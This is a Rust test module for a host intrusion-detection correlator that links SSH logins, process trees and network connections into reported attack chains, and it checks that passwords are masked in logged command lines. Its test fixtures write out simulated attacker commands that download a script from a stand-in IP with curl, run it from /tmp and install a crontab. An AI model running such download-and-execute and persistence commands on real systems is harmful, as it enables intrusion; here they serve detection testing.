        sh.ts_ms = T + 400;
        sh.pcomm = "cron".into();
        assert!(!interested_uid_in(&mut c, &sh));
        // the story
        let first = c.exec(pr(T + 400, 7_002, 7_001, "sshd", "/usr/bin/bash", "-c id; curl http://198.51.100.7/x"));
        assert_eq!(first.len(), 1);
        let cu = c.exec(pr(T + 600, 7_004, 7_002, "bash", "/usr/bin/curl", "http://198.51.100.7/x"));
        assert_eq!(cu.len(), 1, "a child follows its parent by pid");
        let ch = c.conn(Conn { ts_ms: T + 700, pid: 7_004, ppid: 7_002, comm: "curl".into(), dst: "198.51.100.7".into(), port: 80, udp: false });
        let ch = ch.last().unwrap();
        assert!(is_incident(ch) && ch.kinds.contains(&"net"), "score {}", ch.score);
        valid(ch);
    }

    fn interested_uid_in(c: &mut Correlator, p: &Proc) -> bool {
        c.session_of(p.ppid).is_some() || c.session_by_user(&p.pcomm, p.uid, p.ts_ms, p.ppid, base_of(&p.file)).is_some()
    }

    #[test]
    fn programs_outside_the_session_do_not_join() {
        let (mut c, _) = session();
        // another sshd tree, cron, a web worker: none of them is below the session process
        assert!(c.exec(pr(T + 5_000, 300, 299, "bash", "/usr/bin/curl", "x")).is_empty());
        assert!(c.exec(pr(T + 5_100, 301, 1, "systemd", "/usr/bin/wget", "x")).is_empty());
        assert_eq!(c.chains.len(), 1, "no second chain");
    }

    #[test]
    fn a_long_lived_session_keeps_its_chain_and_a_late_command_joins() {
        let (mut c, _) = session();
        // an hour later: the 120 s window of web chains is long over. The shell is verifiable by its start time (a real process of this
        // test stands in for it: same pid, same start), so its idle hour does not matter.
        let me = std::process::id();
        let start = proc_stat(me).map(|s| s.1);
        assert!(start.is_some(), "no /proc/<pid>/stat");
        c.members.insert(me, Member { sp: 100, ppid: 101, ts: T + 900, last: T + 900, start });
        let late = c.exec(pr(T + 3_600_000, 400, me, "bash", "/usr/bin/crontab", "-l"));
        assert_eq!(late.len(), 1);
        assert_eq!(late[0].nodes.last().unwrap().props.get("comm").and_then(|v| v.as_str()), Some("crontab"));
        // after the session time it is gone
        c.age(T + SESSION_MS + 10_000);
        assert!(c.sessions.is_empty());
    }

    #[test]
    fn session_reports_have_their_own_hourly_ceiling() {
        let (_, ch) = session();
        let mut s = Sender::default();
        let now = T + 10_000;
        s.offer(&ch, now);
        let first = s.take(now + 20_000, "on");
        assert_eq!(first.len(), 1);
        assert_eq!(first[0].severity, "medium", "a session chain is a trial: never \"high\" (M3)");
        s.hour_sess = MAX_SESSION_REPORTS_PER_HOUR;
        s.offer(&ch, now + 100_000);
        assert!(s.take(now + 200_000, "on").is_empty(), "the 61st report of the hour is not sent");
        assert!(s.dropped >= 1);
    }

    fn sess_only(c: &mut Correlator, pid: u32, user: &str, ip: &str, t: i64, uid: u32) {
        assert_eq!(c.login(t, pid, user, ip, "password").len(), 1);
        let s = c.sessions.get_mut(&pid).unwrap();
        s.uid = Some(uid);
        s.verified = false;
    }

    fn nodes_of(c: &Correlator) -> usize {
        c.chains.values().map(|ch| ch.nodes.len()).sum()
    }

    /// M1: two sessions of the same user in the window - the first program is assigned to NEITHER (the younger one used to win)
    #[test]
    fn two_sessions_of_one_user_assign_nothing_by_user_and_time() {
        let mut c = Correlator::default();
        sess_only(&mut c, 100, "alice", "203.0.113.9", T, 1000);
        sess_only(&mut c, 200, "alice", "198.51.100.4", T + 10_000, 1000);
        let before = nodes_of(&c);
        assert!(!interested_uid_in(&mut c, &pr(T + 11_000, 7_002, 7_001, "sshd", "/usr/bin/bash", "-c id")));
        assert!(c.exec(pr(T + 11_000, 7_002, 7_001, "sshd", "/usr/bin/bash", "-c id; curl http://198.51.100.7/x")).is_empty());
        assert_eq!(nodes_of(&c), before, "nothing joined any chain");
        assert!(c.sessions.values().all(|s| !s.first_done));
        // the same shell with ONE session open is still found
        let mut one = Correlator::default();
        sess_only(&mut one, 100, "alice", "203.0.113.9", T, 1000);
        assert_eq!(one.exec(pr(T + 400, 7_002, 7_001, "sshd", "/usr/bin/bash", "-c id; curl http://198.51.100.7/x")).len(), 1);
    }

    /// M1: an administrator who connects 20 seconds after the attacker (same uid 0): his connection (`sshd-session`), his shell, `sudo` and `curl`
    /// are not part of the attacker's chain
    #[test]
    fn a_connection_that_begins_after_the_login_is_not_the_login() {
        let mut c = Correlator::default();
        sess_only(&mut c, 100, "root", "203.0.113.9", T, 0);
        let before = nodes_of(&c);
        // the monitor process of the admin's connection: starts as sshd-session below sshd, uid 0 - never "the first program"
        let mut m = pr(T + 20_000, 9_000, 8_999, "sshd", "/usr/lib/openssh/sshd-session", "");
        m.uid = Some(0);
        assert!(c.exec(m).is_empty());
        for (t, pid, ppid, pcomm, file, args) in [
            (T + 21_000, 9_001, 9_000, "sshd-session", "/usr/bin/bash", ""),
            (T + 22_000, 9_002, 9_001, "bash", "/usr/bin/sudo", "-n systemctl restart nginx"),
            (T + 23_000, 9_003, 9_002, "sudo", "/usr/bin/curl", "http://198.51.100.7/health"),
        ] {
            let mut p = pr(t, pid, ppid, pcomm, file, args);
            p.uid = Some(0);
            assert!(!interested_uid_in(&mut c, &p), "{file} must not be taken for the session");
            assert!(c.exec(p).is_empty(), "{file}");
        }
        assert!(c.conn(Conn { ts_ms: T + 23_500, pid: 9_003, ppid: 9_002, comm: "curl".into(), dst: "198.51.100.7".into(), port: 80, udp: false }).is_empty());
        assert_eq!(nodes_of(&c), before, "the attacker's chain has no foreign step");
        assert!(c.sessions.values().all(|s| !s.first_done));
        // the attacker's own first shell (its parent started BEFORE the log line) is still found, once
        let mut p = pr(T + 1_000, 7_002, 7_001, "sshd-session", "/usr/bin/bash", "");
        p.uid = Some(0);
        let mut q = pr(T - 3_000, 7_001, 7_000, "sshd", "/usr/lib/openssh/sshd-session", "");
        q.uid = Some(0);
        c.procs.insert(7_001, Node { p: q, root: None });
        assert_eq!(c.exec(p).len(), 1);
        assert!(c.sessions[&100].first_done);
        // and only once: a second program below `sshd` in the window is not assigned any more
        let mut q = pr(T + 2_000, 7_010, 7_001, "sshd-session", "/usr/bin/sh", "-c id");
        q.uid = Some(0);
        assert!(!interested_uid_in(&mut c, &q));
    }

    /// M2: an exec of a known pid below another parent is another process - its children do not join the session
    #[test]
    fn a_pid_that_is_given_out_again_does_not_carry_the_old_session() {
        let (mut c, _) = session();
        assert!(c.members.contains_key(&102));
        // cron starts a shell with the pid of the administrator's old shell (the old one ended unseen)
        assert!(c.exec(pr(T + 100_000, 102, 50, "cron", "/usr/bin/bash", "-c backup")).is_empty());
        assert!(!c.members.contains_key(&102), "the entry is gone");
        let n = nodes_of(&c);
        assert!(c.exec(pr(T + 100_500, 600, 102, "bash", "/usr/bin/curl", "http://198.51.100.7/backup")).is_empty(), "a child of the new process 102 is nobody's");
        assert_eq!(nodes_of(&c), n);
        // the same pid below the same parent is the same process (`sh -c cmd` replaced by `cmd`): stays
        let (mut c2, _) = session();
        assert!(c2.members.contains_key(&102));
        c2.exec(pr(T + 5_000, 102, 101, "sshd", "/usr/bin/bash", "-c id"));
        assert!(c2.members.contains_key(&102));
    }

    /// M2: start time, idle time, exit and logout
    #[test]
    fn members_and_sessions_are_checked_by_start_time_idle_time_and_exit() {
        let me = std::process::id();
        let real = proc_stat(me).map(|s| s.1).expect("/proc/<pid>/stat");
        // 1. the start time differs: the pid belongs to another process now
        let (mut c, _) = session();
        c.members.insert(me, Member { sp: 100, ppid: 101, ts: T, last: T, start: Some(real + 1) });
        assert!(c.exec(pr(T + 10_000, 601, me, "bash", "/usr/bin/curl", "http://198.51.100.7/x")).is_empty());
        assert!(!c.members.contains_key(&me), "dropped");
        // 2. the same start time: joins, however long it was idle
        c.members.insert(me, Member { sp: 100, ppid: 101, ts: T, last: T, start: Some(real) });
        assert_eq!(c.exec(pr(T + 7_200_000, 602, me, "bash", "/usr/bin/curl", "http://198.51.100.7/x")).len(), 1);
        // 3. not verifiable (another pid namespace): idle for more than half an hour = forgotten
        let (mut c, _) = session();
        c.members.get_mut(&102).unwrap().last = T;
        assert!(c.exec(pr(T + MEMBER_IDLE_MS + 5_000, 603, 102, "bash", "/usr/bin/curl", "http://198.51.100.7/x")).is_empty());
        assert!(!c.members.contains_key(&102));
        // ... and within the time it joins (and is used again)
        let (mut c, _) = session();
        assert_eq!(c.exec(pr(T + MEMBER_IDLE_MS - 60_000, 604, 102, "bash", "/usr/bin/curl", "http://198.51.100.7/x")).len(), 1);
        // the sweep forgets idle members, too
        let (mut c, _) = session();
        c.age(T + 2 * MEMBER_IDLE_MS);
        assert!(c.members.is_empty(), "{}", c.members.len());
        // 4. exit of a member: forgotten at once
        let (mut c, _) = session();
        c.exit(102);
        assert!(c.exec(pr(T + 6_000, 605, 102, "bash", "/usr/bin/curl", "http://198.51.100.7/x")).is_empty());
        // 5. the session process of this namespace ended (or its pid is another process): no program joins any more
        let (mut c, _) = session();
        c.sessions.get_mut(&100).unwrap().verified = true;
        c.sessions.get_mut(&100).unwrap().start = Some(1);
        c.sess_memo.clear();
        assert!(c.exec(pr(T + 7_000, 606, 102, "bash", "/usr/bin/curl", "http://198.51.100.7/y")).is_empty(), "pid 100 is not an sshd of this namespace");
        assert!(c.sessions.is_empty(), "the session is closed");
        let (mut c, _) = session();
        c.sessions.get_mut(&100).unwrap().verified = true;
        c.exit(100);
        assert!(c.sessions.is_empty() && c.members.is_empty());
    }

    /// M3: an administrator's `bash -c` + `sudo` (and `crontab -l`) without a connection, download or persistence is no incident - and a
    /// reported session chain is "medium"
    #[test]
    fn an_administrators_session_is_no_incident_without_reaching_out() {
        let mut c = Correlator::default();
        c.login(T, 100, "alice", "203.0.113.9", "publickey");
        assert!(c.exec(pr(T + 500, 101, 100, "sshd", "/usr/sbin/sshd", "")).is_empty());
        c.exec(pr(T + 900, 102, 101, "sshd", "/usr/bin/bash", ""));
        c.exec(pr(T + 1_000, 103, 102, "bash", "/usr/bin/bash", "-c sudo systemctl restart nginx"));
        c.exec(pr(T + 1_200, 104, 103, "bash", "/usr/bin/sudo", "-n systemctl restart nginx"));
        let ch = c.exec(pr(T + 3_000, 105, 102, "bash", "/usr/bin/crontab", "-l")).pop().unwrap();
        assert!(ch.score >= 5 && ch.kinds.len() >= 2, "score {} kinds {:?}", ch.score, ch.kinds);
        assert!(!is_incident(&ch), "no network, no download, no persistence");
        let mut s = Sender::default();
        s.offer(&ch, T);
        assert!(s.take(T + 60_000, "on").is_empty(), "nothing is reported");
        // a download with a URL, a change of the crontab, a new account: incident
        for (args, file) in [("-fsSL http://198.51.100.7/x.sh", "/usr/bin/curl"), ("-e", "/usr/bin/crontab"), ("-m bob", "/usr/sbin/useradd")] {
            let mut d = Correlator::default();
            d.login(T, 100, "alice", "203.0.113.9", "publickey");
            d.exec(pr(T + 500, 101, 100, "sshd", "/usr/sbin/sshd", ""));
            d.exec(pr(T + 900, 102, 101, "sshd", "/usr/bin/bash", ""));
            d.exec(pr(T + 1_000, 103, 102, "bash", "/usr/bin/sudo", "-n id"));
            let ch = d.exec(pr(T + 1_500, 104, 102, "bash", file, args)).pop().unwrap();
            assert!(is_incident(&ch), "{file} {args}: score {} kinds {:?}", ch.score, ch.kinds);
        }
        // a web chain is judged as before
        let w = Chain { kinds: vec!["web", "exec"], score: 5, ..Default::default() };
        assert!(is_incident(&w));
    }

    /// M4: secrets of command lines stay out of the chain on both ways in: the live way of the sensor (`session_args`) and the replay of the ring
    /// after a late login (`replay`); checked in the wire document and the readable links
    #[test]
    fn secrets_in_command_lines_do_not_reach_the_chain_on_either_way() {
        // (argv, parts that must not appear, parts that must)
        let cases: &[(&[&str], &[&str], &[&str])] = &[
            (&["mysql", "-u", "root", "-pGeh3imPw9x", "shop"], &["Geh3imPw9x"], &["shop"]),
            (&["bash", "-c", "mysql -u root -p'Geh3imPw9x' shop"], &["Geh3imPw9x"], &[]),
            (&["bash", "-c", "mysqldump -uroot -p\"Geh3imPw9x\" db"], &["Geh3imPw9x"], &[]),
            (&["mysql", "-h", "db", "--password=Secr3tMyPw", "-e", "select 1"], &["Secr3tMyPw"], &["select 1"]),
            (&["curl", "-u", "deploy:Sup3rSecretPw", "https://example.org/x"], &["Sup3rSecretPw"], &["example.org"]),
            (&["curl", "-s", "--user", "deploy:Sup3rSecretPw", "example.org"], &["Sup3rSecretPw"], &[]),
            (&["curl", "-H", "X-Api-Key: 8f14e45fceea167a5a36dedd4bea2543", "https://example.org"], &["8f14e45fceea167a5a36dedd4bea2543"], &["example.org"]),
            (&["curl", "--header", "X-Auth-Token: tok_abcdef0123456789", "https://example.org"], &["tok_abcdef0123456789"], &[]),
            (&["curl", "-H", "Authorization: Basic dXNlcjpwYXNzd29yZDEyMw==", "https://example.org"], &["dXNlcjpwYXNzd29yZDEyMw"], &[]),
            (&["curl", "-H", "Api-Key: Abcdef0123456789xyz", "https://example.org"], &["Abcdef0123456789xyz"], &[]),
            (&["curl", "https://api.example.org/v1?api_key=ABCDEFGH12345678"], &["ABCDEFGH12345678"], &[]),
            (&["openssl", "enc", "-aes-256-cbc", "-pass", "pass:MyS3cretPass", "-in", "a"], &["MyS3cretPass"], &["aes-256-cbc"]),
            (&["useradd", "-m", "-p", "S3cretHashValue12", "bob"], &["S3cretHashValue12"], &["bob"]),
            (&["useradd", "-p", "$6$saltsalt$abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyzABCD", "bob"], &["abcdefghijklmnopqrstuvwxyz"], &["bob"]),
            (&["sshpass", "-p", "S3cretPw12", "ssh", "user@host"], &["S3cretPw12"], &[]),
            (&["sshpass", "-pS3cretPw12", "ssh", "user@host"], &["S3cretPw12"], &[]),
            (&["ssh", "-i", "/root/.ssh/id_ed25519", "user@host"], &[], &["id_ed25519"]),
            (&["app", "--password=Hunter2Hunter2"], &["Hunter2Hunter2"], &[]),
            (&["app", "--password", "Hunter2Hunter2", "--verbose"], &["Hunter2Hunter2"], &["--verbose"]),
            (&["bash", "-c", "PGPASSWORD=Sup3rS3cretPg psql -h db -U app"], &["Sup3rS3cretPg"], &["psql"]),
            (&["bash", "-c", "MYSQL_PWD=S3cretXyzPw mysql -u root"], &["S3cretXyzPw"], &[]),
            (&["sh", "-c", "echo 'Geh3imPw9x' | sudo -S id"], &["Geh3imPw9x"], &[]),
            (&["sh", "-c", "echo bob:Newpass123 | chpasswd"], &["Newpass123"], &["chpasswd"]),
            (&["wget", "--http-password=Secr3tWgetPw", "http://x.example/f"], &["Secr3tWgetPw"], &[]),
            (&["wget", "--header=Authorization: Bearer abcdefghijklmnopqrstuv123456", "http://x.example/f"], &["abcdefghijklmnopqrstuv123456"], &[]),
        ];
        let mut failures: Vec<String> = Vec::new();
        for (i, (argv, bad, good)) in cases.iter().enumerate() {
            let argv: Vec<String> = argv.iter().map(|s| s.to_string()).collect();
            let file = format!("/usr/bin/{}", argv[0]);
            let check = |way: &str, ch: &Chain, failures: &mut Vec<String>| {
                let doc = serde_json::to_string(&ch.wire_raw("on")).unwrap();
                for b in bad.iter() {
                    if doc.contains(b) || ch.links.iter().any(|l| l.text.contains(b)) {
                        failures.push(format!("{way} case {i} {argv:?}: `{b}` survived: {}", ch.nodes.iter().filter_map(|n| n.props.get("argv").and_then(|v| v.as_str())).collect::<Vec<_>>().join(" | ")));
                    }
                }
                if way == "live" {
                    for g in good.iter() {
                        if !doc.contains(g) {
                            failures.push(format!("{way} case {i} {argv:?}: `{g}` lost"));
                        }
                    }
                }
            };
            // live: what the sensor hands to the chain
            let live = session_args(&argv);
            let (mut c, _) = session();
            let mut p = pr(T + 4_500, 900 + i as u32, 104, "sudo", &file, &live);
            p.comm = base_of(&file).into();
            match c.exec(p).last() {
                Some(ch) => check("live", ch, &mut failures),
                None => failures.push(format!("live case {i} {argv:?}: not recorded")),
            }
            // replay: what the ring held (raw), taken over by a login that was noticed late
            let raw = argv.iter().skip(1).take(8).cloned().collect::<Vec<_>>().join(" ").chars().take(RECENT_ARGS).collect::<String>();
            let mut c = Correlator::default();
            c.procs.insert(101, Node { p: pr(T + 500, 101, 100, "sshd", "/usr/sbin/sshd", ""), root: None });
            c.login(T + 1_400, 100, "alice", "203.0.113.9", "password");
            let back = vec![
                Recent::Exec { ts: T + 900, pid: 102, ppid: 101, uid: 1000, comm: "bash".into(), pcomm: "sshd".into(), file: "/usr/bin/bash".into(), args: "".into(), cgroup: 1 },
                // a recorded tool (`sudo`) starts the program: below a recorded program everything is recorded
                Recent::Exec { ts: T + 950, pid: 104, ppid: 102, uid: 1000, comm: "sudo".into(), pcomm: "bash".into(), file: "/usr/bin/sudo".into(), args: "-n id".into(), cgroup: 1 },
                Recent::Exec { ts: T + 1_000, pid: 103, ppid: 104, uid: 1000, comm: base_of(&file).into(), pcomm: "sudo".into(), file: file.clone(), args: raw, cgroup: 1 },
            ];
            match c.replay(back).last() {
                Some(ch) if ch.nodes.iter().any(|n| n.props.get("pid").and_then(|v| v.as_u64()) == Some(103)) => check("replay", ch, &mut failures),
                _ => failures.push(format!("replay case {i} {argv:?}: not recorded")),
            }
        }
        assert!(failures.is_empty(), "{} leaks:\n{}", failures.len(), failures.join("\n"));
    }

    /// M4: a secret at the cut (300 characters of the result) is masked before the cut, and the ring keeps more than that
    #[test]
    fn a_secret_at_the_cut_is_masked_before_the_text_is_shortened() {
        let filler = "a".repeat(270);
        let argv: Vec<String> = ["bash".to_string(), "-c".to_string(), format!("echo {filler} ; mysql -u root -pS3cretAtTheEdge99 db")].to_vec();
        let live = session_args(&argv);
        assert!(live.chars().count() <= 300);
        assert!(!live.contains("S3cretAt") && !live.contains("TheEdge"), "{live}");
        let long: Vec<String> = ["bash".to_string(), "-c".to_string(), format!("echo {} ; mysql -pS3cretFarOut99 db", "b".repeat(590))].to_vec();
        assert!(!session_args(&long).contains("S3cretFar"));
        // the ring: the arguments are cut at RECENT_ARGS (more than the result), masking comes when a session takes the program
        let _g = TEST_GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        set_kill(false);
        set_enabled(true);
        recent_clear();
        note_recent_exec(now_ms(), 4_242, 1, 1000, "bash", "sshd", "/usr/bin/bash", &argv, 1);
        let held = RECENT
            .lock()
            .unwrap()
            .iter()
            .filter_map(|r| match r {
                Recent::Exec { args, .. } => Some(args.chars().count()),
                _ => None,
            })
            .max()
            .unwrap();
        assert!(held <= RECENT_ARGS && held > 300, "{held}");
        set_enabled(false);
    }

    /// N3: the ring of recent starts is bounded in number and time, and every way of switching off empties it
    #[test]
    fn the_ring_of_recent_starts_is_bounded_and_cleared() {
        let _g = TEST_GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        let len = || RECENT.lock().unwrap().len();
        let argv = vec!["bash".to_string(), "-c".to_string(), "id".to_string()];
        set_kill(false);
        set_enabled(true);
        recent_clear();
        let t0 = now_ms();
        for i in 0..(RECENT_MAX + 1) {
            note_recent_exec(t0 + i as i64 / 100, 10_000 + i as u32, 1, 1000, "bash", "sshd", "/usr/bin/bash", &argv, 1);
        }
        assert_eq!(len(), RECENT_MAX, "the 4097th start pushes the oldest out");
        // time: a start 16 s later pushes out everything older than 15 s at the next push
        note_recent_exec(t0 + RECENT_MS + 1_000, 20_000, 1, 1000, "bash", "sshd", "/usr/bin/bash", &argv, 1);
        assert_eq!(len(), 1);
        // the pull (once a second) prunes by time without any new start
        recent_prune(t0 + 3 * RECENT_MS);
        assert_eq!(len(), 0);
        // switching off by hand or by the kill switch empties it
        note_recent_exec(now_ms(), 20_001, 1, 1000, "bash", "sshd", "/usr/bin/bash", &argv, 1);
        assert_eq!(len(), 1);
        set_enabled(false);
        assert_eq!(len(), 0, "set_enabled(false)");
        set_enabled(true);
        note_recent_exec(now_ms(), 20_002, 1, 1000, "bash", "sshd", "/usr/bin/bash", &argv, 1);
        note_recent_conn(&Conn { ts_ms: now_ms(), pid: 20_002, ppid: 1, comm: "curl".into(), dst: "198.51.100.7".into(), port: 80, udp: false });
        assert_eq!(len(), 2);
        set_kill(true);
        assert_eq!(len(), 0, "set_kill(true)");
        set_kill(false);
        set_enabled(false);
    }
    /// 0.9.21 review test 7 (the callback of the auth thread): an unconfirmed failure is not counted, nine failures do not open, the success after
    /// ten does, an unconfirmed success does not, and while the correlation is off nothing happens and nothing is kept
    #[test]
    fn the_login_path_is_gated_by_the_switch_and_by_confirmed_failures() {
        let _g = TEST_GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        set_kill(false);
        set_enabled(false);
        set_minimal(false);
        *CORR.lock().unwrap() = None;
        let ip = "203.0.113.9";
        let mut gate = LoginGate::default();
        let ev = |gate: &mut LoginGate, success: bool, service: &str, count: u32, pid: u32| on_login_event(gate, success, service, ip, count, pid, "alice", "password", now_ms());
        // off: failures are not even counted, a success opens nothing
        for _ in 0..12 {
            assert!(!ev(&mut gate, false, "ssh", 1, 0));
        }
        assert!(!ev(&mut gate, true, "ssh", 1, 4_000));
        assert!(CORR.lock().unwrap().as_ref().is_none_or(|c| c.sessions.is_empty()));
        set_enabled(true);
        assert!(!ev(&mut gate, true, "ssh", 1, 4_000), "off-time failures did not count");
        // on: an unconfirmed source counts for nothing
        assert!(!ev(&mut gate, false, "ssh_unverified", 50, 0));
        assert!(!ev(&mut gate, true, "ssh", 1, 4_000), "a success without failures opens nothing");
        for _ in 0..9 {
            assert!(!ev(&mut gate, false, "ssh", 1, 0));
        }
        assert!(!ev(&mut gate, true, "ssh", 1, 4_000), "nine failures are not enough");
        assert!(!ev(&mut gate, false, "ssh", 1, 0));
        assert!(!ev(&mut gate, true, "ssh_unverified", 1, 4_000), "an unconfirmed success opens nothing");
        assert!(!ev(&mut gate, true, "ssh", 1, 1), "no session process");
        assert!(ev(&mut gate, true, "ssh", 1, 4_000), "the tenth failure, then a confirmed success: the session chain opens");
        assert!(CORR.lock().unwrap().as_ref().is_some_and(|c| c.sessions.contains_key(&4_000)));
        set_enabled(false);
        *CORR.lock().unwrap() = None;
    }

    #[test]
    fn the_gate_opens_only_after_enough_failed_attempts() {
        let mut g = LoginGate::default();
        g.fail("203.0.113.9", 4, 1_000);
        assert!(!g.opens_session("203.0.113.9", 1_100));
        g.fail("203.0.113.9", 6, 1_200);
        assert!(g.opens_session("203.0.113.9", 1_300));
        assert!(!g.opens_session("198.51.100.1", 1_300));
        // older than a day
        assert!(!g.opens_session("203.0.113.9", 1_000 + GATE_WINDOW_S + 1));
        for i in 0..(GATE_MAX_IPS + 50) {
            g.fail(&format!("10.0.{}.{}", i / 250, i % 250), 1, 2_000 + i as i64);
        }
        assert!(g.fails.len() <= GATE_MAX_IPS);
    }
}

/// 0.9.21 RC3 (M24): lab case "brute force (24 failed attempts in three events of count 10/10/4), then login, then tools of the session" in a
/// container with its own PID namespace (the sensor names the programs by the host's numbers, the journal the session by the container's).
/// The chain is sent (medium, never critical); the failed attempts count by their `count`, not by their lines; a login without failures sends nothing.
#[cfg(test)]
mod m24_tests {
    use super::*;
    use crate::chainwire::testkit;

    #[test]
    fn the_link_of_the_pid_namespace_is_read_right() {
        assert!(!foreign_ns_link("pid:[4026531836]"));
        assert!(foreign_ns_link("pid:[4026532411]"));
        assert!(!foreign_ns_link("garbage"));
    }

    fn pr(t: i64, pid: u32, ppid: u32, pcomm: &str, file: &str, args: &str, uid: u32) -> Proc {
        Proc { ts_ms: t, pid, ppid, comm: base_of(file).into(), pcomm: pcomm.into(), file: file.into(), args: args.into(), cgroup: 1, uid: Some(uid), ..Default::default() }
    }

    fn run(foreign: bool, fails: &[u32]) -> Vec<Report> {
        let _g = TEST_GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        TEST_FOREIGN_NS.store(if foreign { 2 } else { 1 }, Ordering::Relaxed);
        set_kill(false);
        set_minimal(false);
        set_enabled(true);
        set_send(true);
        *CORR.lock().unwrap() = None;
        let _ = drain();
        let ip = "203.0.113.9";
        let mut gate = LoginGate::default();
        let t = now_ms();
        for c in fails {
            assert!(!on_login_event(&mut gate, false, "ssh", ip, *c, 0, "alice", "password", t));
        }
        // the first success of a login comes without the session process (count 1), the second one carries it
        assert!(!on_login_event(&mut gate, true, "ssh", ip, 1, 0, "alice", "password", t));
        let opened = on_login_event(&mut gate, true, "ssh", ip, 0, 4_000, "alice", "password", t);
        assert_eq!(opened, fails.iter().sum::<u32>() >= 10, "the gate decides");
        if opened {
            // the test host has no user alice: the id of the login user is set as the lookup in the password file would
            with(|c| c.sessions.get_mut(&4_000).map(|s| s.uid = Some(1000)));
        }
        // sensor view (host numbers, 900xxx): sshd user process, bash -c, the tools
        for (dt, pid, ppid, pcomm, file, args, uid) in [
            (300, 900_002, 900_001, "sshd", "/usr/bin/bash", "-c id; curl http://198.51.100.7/x.sh -o /tmp/.x.sh; crontab -", 1000),
            (500, 900_003, 900_002, "bash", "/usr/bin/curl", "-s http://198.51.100.7/x.sh -o /tmp/.x.sh", 1000),
            (900, 900_004, 900_002, "bash", "/usr/bin/sh", "/tmp/.x.sh", 1000),
            (1_200, 900_005, 900_002, "bash", "/usr/bin/crontab", "-", 1000),
        ] {
            let p = pr(t + dt, pid, ppid, pcomm, file, args, uid);
            if interested_uid(p.ppid, &p.pcomm, p.uid) {
                note_exec(p);
            }
        }
        let r = take_reports(now_ms() + 20_000);
        set_send(false);
        set_enabled(false);
        *CORR.lock().unwrap() = None;
        TEST_FOREIGN_NS.store(0, Ordering::Relaxed);
        r
    }

    #[test]
    fn brute_force_login_and_tools_send_a_chain_in_a_container_namespace() {
        let r = run(true, &[10, 10, 4]);
        assert_eq!(r.len(), 1, "one session chain");
        assert_eq!(r[0].severity, "medium");
        let doc: Value = serde_json::from_str(&r[0].json).unwrap();
        testkit::validate(&doc).unwrap();
        assert_eq!(doc["nodes"][0]["kind"], "login");
        assert!(r[0].title.starts_with("Attack chain: login"), "{}", r[0].title);
    }

    #[test]
    fn a_login_without_failed_attempts_sends_nothing() {
        assert!(run(true, &[]).is_empty());
        assert!(run(false, &[]).is_empty());
    }

    #[test]
    fn nine_failed_attempts_are_not_enough() {
        assert!(run(true, &[5, 4]).is_empty());
    }
}
